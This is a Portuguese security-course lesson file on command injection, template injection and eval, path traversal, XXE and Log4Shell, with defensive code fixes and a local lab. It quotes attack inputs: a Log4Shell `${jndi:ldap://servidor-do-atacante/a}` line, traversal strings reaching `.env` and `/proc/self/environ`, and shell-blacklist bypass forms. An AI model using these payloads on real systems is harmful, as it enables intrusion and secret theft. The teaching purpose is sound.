---
name: aula-6-2
description: Aula 6.2, injeção de comando, de template e eval, path traversal e XXE, os casos em que o servidor executa, abre ou resolve algo nomeado pelo usuário, com Log4Shell como o extremo de dado que vira busca. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 6.2: Comando, template, caminho e XML

**Goal:** o aluno reconhece no próprio código os pontos em que o servidor executa, abre ou resolve algo que o usuário nomeou (shell, template, `eval`, caminho de arquivo, entidade XML), corrige cada um pelo mecanismo e não por lista negra (`execFile` com argumentos em lista, template fixo, caminho resolvido e contido ou ID, parser sem DTD) e sabe achar XML onde ninguém escolheu XML.

Contexto para discorrer, do seu jeito: três pedidos comuns. "Faça uma tela que testa se o servidor do cliente responde." "Deixe cada loja personalizar o e-mail de confirmação." "Mostre a imagem cujo nome vem na URL." Nos três, o usuário dá um nome ou um texto, e o seu servidor **faz alguma coisa** com ele: executa, monta, abre. É a 6.1 de novo, com outros interpretadores no lugar do banco.

Cada marco é um desses interpretadores: o shell, o motor de template, o sistema de arquivos, o parser de XML (*parser* é o programa que lê um texto num formato e o transforma em dados) e, no fim, um que ninguém imaginava que interpretasse, o logger. A pergunta se repete em todos: *quem lê esse texto, e o que esse leitor considera instrução?* A resposta também se repete. Lista de caracteres proibidos perde; o que funciona é tirar do texto o poder de ser instrução.

Fica para depois: servidor que busca URL (6.3), upload e SVG servido (6.4), deserialização (6.5), inventário de dependências (8.3) e código gerado por LLM (9.5).

## Antes de começar

- **Dois canais** (6.1): comando por um lado, dado por outro. Com o parâmetro, o banco nunca lê o valor como comando.
- **Allowlist** (6.1): lista curta do que é aceito; o resto é recusado. A lista negra é o contrário, e depende de você lembrar de tudo o que é perigoso.
- **Shell**: o programa que lê a linha digitada no terminal e decide o que executar. Para ele, espaço, `;`, `|` e `$` têm significado.
- **XML em login corporativo** (4.4): o SAML carrega a identidade do usuário num documento XML. XML aparece onde a gente não pediu.

## Como explicar

### shell

**Comece por:** "no terminal, o que acontece se eu escrever dois comandos separados por ponto e vírgula?". Rodam os dois. "E quem foi que entendeu o ponto e vírgula, o `ping`?". Não: foi o shell.

**A ideia:** `exec('ping -c 2 ' + host)` parece rodar o `ping`. Na verdade, abre um shell e entrega a ele a frase inteira. O shell lê a frase pela gramática dele, em que `;`, `&&`, `|`, `$()`, crase e quebra de linha separam ou criam comandos. Se `host` veio de fora, quem está fora escreve parte da frase.

O `execFile` chama o programa direto, sem shell no meio, e recebe os argumentos numa **lista**. São os dois canais da 6.1: o programa de um lado, os valores do outro. Um `;` dentro de um item é só um caractere esquisito num nome de host que não existe.

Sobra uma fresta. O shell saiu, mas o programa ainda lê os próprios argumentos, e para ele um valor que começa com `-` é uma **opção**. Programas como `git`, `curl` e `tar` têm opções que gravam arquivo ou executam comando. Chama-se injeção de argumento.

**Mostre:**

```ts
import { execFile } from 'node:child_process'
import { promisify } from 'node:util'
const rodar = promisify(execFile)

// errado: exec(`ping -c 2 ${host}`)   → o shell lê a frase inteira

// certo: sem shell, argumentos em lista, e o valor não pode parecer opção
if (!/^[a-z0-9][a-z0-9.-]{0,252}$/i.test(host)) return recusar()
await rodar('ping', ['-c', '2', host], { timeout: 5000 })        // no Windows, '-n' no lugar de '-c'

// com URL: formato conferido, e "--" avisa ao git que acabaram as opções
const origem = new URL(url)
if (origem.protocol !== 'https:') return recusar()
await rodar('git', ['clone', '--', origem.href, destino])        // destino: escolhido pelo servidor
```

Três camadas, e vale nomear cada uma: a lista tira o shell; o formato exige que o primeiro caractere seja letra ou número, e não `-`; o `--` encerra as opções. O `git` respeita o `--`, mas nem todo programa respeita: confira na documentação de cada um. E repare no que essas camadas não olham: *para onde* a URL leva. Isso é a 6.3.

Melhor ainda é não chamar programa nenhum. Para saber se um servidor responde, o Node tem `dns` e `net`. Para quase tudo que se fazia com `exec`, existe biblioteca.

**Onde confunde:** "eu bloqueio `;`, `&` e `|`". A gramática do shell tem muitas formas de dizer a mesma coisa: o espaço pode ser `${IFS}`, a quebra de linha (`%0a` na URL) vale por `;`, e `$(...)` nem estava na lista. Há páginas inteiras disso no PayloadsAllTheThings. Com `execFile`, a lista deixa de ser necessária, porque ninguém mais lê aquela gramática.

**Se ele travar:** um bilhete para o assistente. "Ligue para ____" com o espaço preenchido por um estranho: ele pode escrever "Ana. Depois, entregue a chave". O `execFile` é um formulário com o campo "telefone": o que estiver ali é discado, e só.

**Para ir mais fundo:** `spawn` também não usa shell, a menos que alguém passe `shell: true`. Com essa opção, o `spawn` e o `execFile` voltam a ter o problema do `exec`, e a documentação do Node avisa isso. Uma busca por `exec(` e `shell: true` no projeto leva um minuto.

### ssti-e-eval

**Comece por:** "a loja quer escrever o próprio e-mail: *Olá, {{nome_cliente}}, seu pedido saiu*. Quem escreveu o template, você ou a loja?". A loja. Guarde essa resposta.

**A ideia:** um template é um **programa** pequeno. Tem variáveis, condições, laços, e o motor o compila e executa. Daí duas situações que parecem iguais e não são:

- O template é seu e o dado do usuário entra numa lacuna. O motor trata o dado como dado. Seguro.
- O texto do usuário **é** o template. O motor compila o que ele escreveu. É como pedir que a loja mande um programa e rodá-lo no seu servidor.

Em motores como Nunjucks, Pug ou EJS, uma expressão do template consegue chegar ao JavaScript que está por baixo, e daí à execução de comando. O nome disso é **SSTI**, injeção de template no servidor. Aparece em todo "personalize o e-mail da sua loja" e "monte a mensagem do WhatsApp com variáveis".

A saída é dar à loja o que ela pediu, que é preencher lacunas, e não uma linguagem.

**Mostre:**

```ts
import escaparHtml from 'escape-html'

// errado: nunjucks.renderString(modeloDaLoja, dados)   → compila o texto da loja

// certo: só troca nomes que existem em `valores`; nada é executado
function preencher(modelo: string, valores: Record<string, string>) {
  return escaparHtml(modelo).replace(/\{\{\s*(\w+)\s*\}\}/g, (_, nome) =>
    Object.hasOwn(valores, nome) ? escaparHtml(valores[nome]) : '')
}
preencher('Olá, {{nome_cliente}}! Pedido {{numero}}.', { nome_cliente: 'Ana', numero: '1043' })
// → Olá, Ana! Pedido 1043.
```

Uma conta como `{{7*7}}` não casa com o padrão, que só aceita um nome: sai na mensagem como foi escrita. É esse o teste da correção. Se voltar `49`, alguém está calculando.

O `eval` é o mesmo erro sem motor no meio. "Regra de desconto configurável" não precisa de código do usuário. Precisa de uma gramática pequena, em que só existe o que você definiu:

```ts
// a regra é dado: { campo: 'total', operador: '>=', valor: 20000, desconto: 10 }
const Regra = z.object({
  campo: z.enum(['total', 'itens']),
  operador: z.enum(['>=', '<']),
  valor: z.number(),
  desconto: z.number().min(0).max(50),
})
const r = Regra.parse(regraDaLoja)
const atende = r.operador === '>=' ? pedido[r.campo] >= r.valor : pedido[r.campo] < r.valor
```

**Onde confunde:** "template é perigoso, então não uso". Template fixo com dado dentro é o jeito certo de montar página. O perigo é quem escreve o template. E "testei `{{7*7}}` e voltou igual, estou seguro": essa é a sintaxe do Nunjucks (e do Jinja e do Twig). No EJS é `<%= 7*7 %>`, no Pug é `#{7*7}`. Uma sonda só descarta os motores daquela sintaxe.

**Se ele travar:** a diferença entre preencher uma ficha e escrever a receita. Na ficha, o cliente põe o nome. Na receita, ele manda na sua cozinha.

**Para ir mais fundo:**

- Se a loja precisa mesmo de condições e laços, use um motor feito para template de terceiros, com limites. O Liquid é o exemplo clássico.
- As **opções** do motor também são instrução. Passar `req.query` inteiro como objeto de render no EJS 3.1.6 dava execução de comando (CVE-2022-29078). Passe um objeto seu, campo a campo.
- Fazem parte da família: `eval`, `new Function` e `setTimeout` com texto no lugar da função.
- O módulo `vm` do Node não serve de cercado: a própria documentação diz que ele não é mecanismo de segurança. Rodar código de LLM é a 9.5.

### traversal

**Comece por:** a pergunta de previsão do marco. Peça para ele fazer no papel, apagando cada `../` que enxergar, uma vez.

**A ideia:** num caminho, `..` quer dizer "suba uma pasta". Se o nome do arquivo vem da URL, quem está fora pode subir quantas vezes quiser e descer em outro lugar. O que interessa a ele é o `.env`, o código e, no Linux, o `/proc/self/environ`, onde ficam as variáveis do processo, inclusive as chaves.

O `path.join` não protege. Ele **normaliza**: faz a conta dos `..` e devolve o caminho final, mesmo que fique fora da pasta. O `path.resolve` tem uma surpresa a mais: se o nome é um caminho absoluto, a base é ignorada.

Filtrar o texto também falha, e a conta do papel mostra por quê: ao remover o `../` do meio de `....//`, as sobras se juntam e formam outro `../`. O `....//....//.env` do marco sai do filtro como `../../.env`.

A correção inverte a ordem. Primeiro deixe o sistema calcular o caminho final; depois olhe **onde ele caiu**.

**Mostre:**

```ts
const PASTA = path.resolve('imagens')

// errado: readFile(path.join(PASTA, nome))

// certo: resolve, e confere o resultado
const alvo = path.resolve(PASTA, nome)
if (!alvo.startsWith(PASTA + path.sep)) return recusar()
return readFile(alvo)

// melhor: o cliente manda um ID, e o caminho sai do seu banco
const { rows } = await pool.query(
  'SELECT caminho FROM imagens WHERE id = $1 AND loja_id = $2', [id, sessao.lojaId])
if (!rows[0]) return naoEncontrado()
return readFile(path.join(PASTA, rows[0].caminho))               // caminho gerado pelo servidor
```

Por que funciona: não importa com quantos truques o nome foi escrito. Todos terminam num caminho final, e só existe uma pergunta sobre ele: está dentro da pasta? Na versão com ID, nem a pergunta sobra, e ainda dá para conferir de quem é o arquivo.

**Onde confunde:** o `+ path.sep` parece enfeite. Sem ele, `/app/imagens-privadas` também "começa com" `/app/imagens`. E "eu removo o `../`": além do `....//`, há a forma codificada (`%2e%2e%2f`), a codificada duas vezes (`%252e`), quando algo no caminho decodifica duas vezes, e o `..\` do Windows.

**Se ele travar:** um visitante num prédio. Proibir a palavra "subir" não adianta, porque ele diz de outro jeito. Olhe em que andar ele saiu do elevador.

**Para ir mais fundo:** link simbólico é um atalho no disco, e o `path.resolve` não o segue, só faz conta com texto. Se a pasta pode conter links, compare os caminhos reais, com `fs.realpath` no alvo e na pasta. O mesmo erro volta na escrita, ao extrair um zip (Zip Slip, 6.4).

### xxe

**Comece por:** "qual parte do seu sistema lê XML?". Quase todos respondem "nenhuma". Anote a resposta e volte a ela no fim do marco.

**A ideia:** um documento XML pode trazer, no começo, um bloco chamado **DTD** (a linha `<!DOCTYPE ...>`). Nele se declaram **entidades**, que são apelidos: o parser troca `&x;` pelo conteúdo do apelido. Até aí, é abreviação.

O problema é que o apelido pode apontar para fora do documento, para um arquivo do servidor ou um endereço. O parser obediente vai lá, lê e cola o conteúdo no lugar do `&x;`. Quem mandou o documento escolheu o que o seu servidor leu. É o **XXE**, entidade externa de XML. Se o apelido aponta para um endereço `http://`, o servidor faz a requisição, e já é a 6.3.

Mesmo sem nada externo, apelido que se expande em apelido cresce até derrubar o processo (*billion laughs*).

Planilha e NF-e não precisam de DTD para nada. Então a correção é recusar o recurso inteiro.

**Mostre:** primeiro, onde está o XML que ninguém escolheu.

| O que chega | Onde está o XML |
|---|---|
| logo em `.svg` | o arquivo inteiro; quem o converte em PNG no servidor lê esse XML |
| planilha `.xlsx`, documento `.docx` | é um zip cheio de XMLs |
| NF-e | o arquivo inteiro |
| login SAML (4.4) | a resposta do provedor de identidade |

Depois, a leitura de uma NF-e:

```ts
import { XMLParser } from 'fast-xml-parser'

function lerNota(bytes: Buffer) {
  if (bytes.length > 1024 * 1024) throw new Error('arquivo grande demais')
  const texto = bytes.toString('utf8')                           // eu decido a codificação
  if (/<!DOCTYPE/i.test(texto)) throw new Error('XML com DTD não é aceito')
  return new XMLParser({ parseTagValue: false }).parse(texto)    // CNPJ fica texto, com o zero da frente
}
```

Sem DTD não há onde declarar entidade, nem externa nem em cascata. Repare que isso não é a lista negra dos outros marcos: não se procura um valor perigoso entre infinitas grafias, recusa-se um recurso do formato que só se escreve de um jeito, no texto que o parser vai ler.

Na planilha, o XML está dentro do zip, e quem o abre é a biblioteca. Então a conferência é nela, antes de aceitar: quem faz o parse, se ele resolve entidade externa e se dá para desligar DTD. Se a documentação não responde, procure outra biblioteca.

**Onde confunde:** "não uso XML" e "o arquivo não termina em `.xml`". A extensão não diz o que há dentro. E existe uma armadilha de nome: na libxml2, a opção `noent` parece dizer "sem entidades" e faz o oposto, *liga* a substituição. `noent: true` num código gerado por IA é achado de revisão.

**Se ele travar:** um contrato que diz "anexo A: ver a gaveta do diretor". O assistente aplicado vai à gaveta, copia o que achou e devolve tudo grampeado para quem escreveu o contrato. A correção é não aceitar contrato com anexo apontado.

**Para ir mais fundo:**

- Em Node, os parsers mais usados escritos em JavaScript não buscam entidade externa. O risco aparece em dois lugares: um pacote que usa por baixo a libxml2, biblioteca escrita em C, com `noent: true`; ou o arquivo entregue a uma ferramenta em Java ou Python ou a um conversor de documento.
- A OWASP recomenda o mesmo: desligar DTD sempre que possível. Se o parser tem essa opção, ligue-a também.
- O conteúdo não precisa voltar na resposta para haver estrago: existe XXE **cega**, em que o dado sai por outro caminho, como uma requisição que o próprio parser faz. Recusar o DTD fecha essa também.

### log4shell

**Comece por:** "o seu servidor registra o navegador de cada visitante no log. Quem escreve esse texto?". O visitante. "E quem lê?". Primeiro o logger, antes de qualquer pessoa.

**A ideia:** ninguém pensa no logger como interpretador. Ele recebe um texto e grava. O Log4j, biblioteca de log do mundo Java, fazia uma coisa a mais: se a mensagem trouxesse uma expressão entre `${` e `}`, ele a resolvia antes de gravar. Uma dessas expressões, a `jndi`, mandava **buscar** algo em outro servidor. O dado virou busca, e a busca trouxe código, que rodou. Os detalhes estão no caso real, logo abaixo.

Aqui a lição vira duas defesas. A primeira é a desta aula inteira: mensagem é sua, dado vai à parte. A segunda é para o dia em que a falha está numa biblioteca que você nem sabia que usava: um servidor que **não consegue sair** para a internet livremente não busca o código do atacante.

**Mostre:**

```ts
// o texto da mensagem é fixo; o dado vai num campo próprio (pino)
logger.info({ navegador: req.headers['user-agent'] }, 'login recusado')
```
```yaml
# compose: o serviço que está só nesta rede fala com o banco, e não com a internet
networks:
  interna:
    internal: true
```

Seja honesto sobre o primeiro trecho: separar mensagem e dado é o hábito certo, mas quem corrigiu o Log4Shell foi a atualização da biblioteca. Hábito não conserta dependência com falha.

**Onde confunde:** "bloqueei a saída, estou imune". O código Java que viria de fora deixou de ser carregado, e isso cortou a pior parte. Mas um `${env:...}` dentro do nome do host ainda vazava segredo pela própria consulta de DNS, que costuma passar. Bloquear a saída é uma camada, não a correção.

**Se ele travar:** um livro de visitas. Você espera que o porteiro guarde o que foi escrito. O Log4j era o porteiro que lia "vá ao endereço tal e faça o que disserem" e ia.

**Para ir mais fundo:** as perguntas que sobram são "eu uso essa biblioteca?" e "alguma dependência minha usa?". Quem responde é o inventário (8.3). A correção saiu na versão 2.15.0 do Log4j, e falhas vizinhas pediram outras atualizações logo depois: na hora de corrigir, confira a página oficial de segurança em vez de parar na primeira versão.

## Marcos

`node .claude/scripts/trilha.js milestone 6.2 <id>`:

- `shell`: ele sabe por que `exec` com string é shell e `execFile` com lista não, e o que sobra sem shell. *Conceito:* você trocou `exec` por `execFile('git', ['clone', url, destino])`, com `url` vinda do cliente; ainda há injeção? Caça quem acha que tirar o shell elimina a injeção e esquece o valor que começa com `-`.
- `ssti-e-eval`: ele distingue dado dentro do template de texto compilado como template, e troca `eval` por um interpretador limitado.
- `traversal`: ele contém o caminho resolvido ou troca nome por ID. *Previsão, antes:* a rota faz `readFile(path.join(PASTA, nome))` e, antes, remove toda ocorrência de `../` do nome, uma vez; o que `....//....//.env` vira? Caça quem acha que filtrar a sequência resolve.
- `xxe`: ele acha XML onde ninguém escolheu XML e desliga DTD e entidades. *Aplicação:* um cliente quer importar o catálogo por planilha `.xlsx` e outro por NF-e; onde está o XML em cada caso e o que você confere na biblioteca antes de aceitar? Caça quem não vê XML em arquivo que não termina em `.xml`.
- `log4shell`: ele conta o caso como dado que vira busca e sabe que bloquear a saída de rede cortou parte do ataque.

## Caso real

Log4Shell (CVE-2021-44228, dez. 2021). No Log4j 2, das versões 2.0-beta9 a 2.14.1 (menos as correções 2.3.1 e 2.12.2), a substituição de lookups nas mensagens de log aceitava `${jndi:ldap://servidor-do-atacante/a}`: bastava o texto chegar a qualquer campo logado (User-Agent, nome de usuário, mensagem de chat) para o servidor buscar e executar código remoto, sem autenticação. A CISA tratou como exploração ativa e disseminada, e o trabalho mais longo foi descobrir onde havia Log4j (fonte no `referencias.md`). Lição: qualquer componente que interpreta o dado que recebe é um interpretador, mesmo o logger; e inventário de dependências (8.3) é o que responde "estou exposto?".

## Laboratório

**O que dá para fazer hoje.** Quase tudo. O vulnerable-node já está no kit (na caixa, `cd ~/oficina/kit && ./oficina subir vulnerable-node`), e os passos 1 a 3 valem como estão. O lab do passo 4 é [Exploiting XXE via image file upload](https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload), gratuito, nível Practitioner (o médio). Do passo 5, o Balcão ainda não foi publicado e o WebGoat não vem no kit. Se quiser algo no lugar, ele confere o próprio projeto: procura onde o código chama `exec`, monta caminho com nome vindo do usuário ou abre XML e planilha; troca por `execFile` com lista, por ID ou por um leitor sem entidade externa; e está certo quando a entrada maldosa é recusada e o uso normal continua.

**Corrigir o que atacou.** O comando e o caminho ele corrige no passo 2. O `eval`, que o vulnerable-node não tem, ele vê no NodeGoat, um app de treino da OWASP que deixa a correção em comentário ao lado da falha.

- **Abra** [contributions.js, linhas 28 a 63](https://github.com/OWASP/NodeGoat/blob/c5cb68a7084e4ae7dcc60e6a98768720a81841e8/app/routes/contributions.js#L28-L63). É só leitura, no navegador; não precisa instalar.
- **Procure** os três campos do formulário que passam por `eval` para virar número, e a correção comentada logo abaixo.
- **Escolha** entre o `parseInt` do comentário e o `Number`, rodando `node -e "console.log(parseInt('10abc'), Number('10abc'))"`. *Esperado:* `10 NaN`. Os dois tiram o código do caminho, porque nenhum executa texto. O `Number` ainda recusa o lixo, e combina com a conferência de faixa que já existe mais abaixo.
- **Entendeu se** ele explica por que essa conferência (`isNaN`, menor que zero, mais de 30%) não protegia nada: quando ela roda, o texto do atacante já foi executado na linha do `eval`.

Ele traz para a sala: os payloads de antes e depois, o diff e o lab de XXE resolvido. O laboratório é opcional e não segura a aula.

Na oficina, outra janela, alvos locais.

1. vulnerable-node pelo kit da oficina, na rede `lab` (este lab dá execução de comando no contêiner, e ele não pode ter saída). Lab 16: injete um segundo comando na ferramenta de ping. Lab 15: leia um arquivo fora da pasta de imagens.
2. Corrija: `execFile` com argumentos em lista (ou sem binário nenhum) e o caminho resolvido conferido contra a pasta, ou ID no lugar do nome. Reconstrua e repita os payloads; `npm run verify:fixes` (com `APP_URL` no endereço do kit) diz `PASS` em `15-path-traversal` e `16-command-injection`.
3. Escolha no PayloadsAllTheThings (página Command Injection) um payload que furaria uma lista negra de `;`, `&` e `|`, e explique por que a sua correção não depende de lista.
4. PortSwigger: lab "Exploiting XXE via image file upload" (SVG com entidade externa).
5. Opcional: lição de XXE do WebGoat, ou, no Balcão, a importação de catálogo por planilha.

Passa se os payloads de antes falham, o payload escolhido contornaria uma lista negra mas não a correção, e o lab de XXE está resolvido.

## Para fixar

No fim, ele deveria conseguir dizer, sem olhar:

- `exec` entrega uma frase ao shell; `execFile` entrega um programa e uma lista. E, mesmo sem shell, valor que começa com `-` pode virar opção.
- Dado dentro do meu template é seguro; texto do usuário usado como template é programa dele no meu servidor.
- Eu não procuro `../` no nome: resolvo o caminho e vejo onde ele caiu. Melhor ainda, recebo um ID.
- Planilha, SVG e NF-e são XML, e nenhum parser meu aceita DTD de fora.
- Qualquer peça que interpreta o que recebe é um interpretador, até o logger.

Onde isso entra: ele procura no projeto `exec(`, `shell: true`, `eval(`, `renderString` e `readFile(`, e em cada um responde quem escreveu o texto que chega ali.

Próxima: 6.3, SSRF.
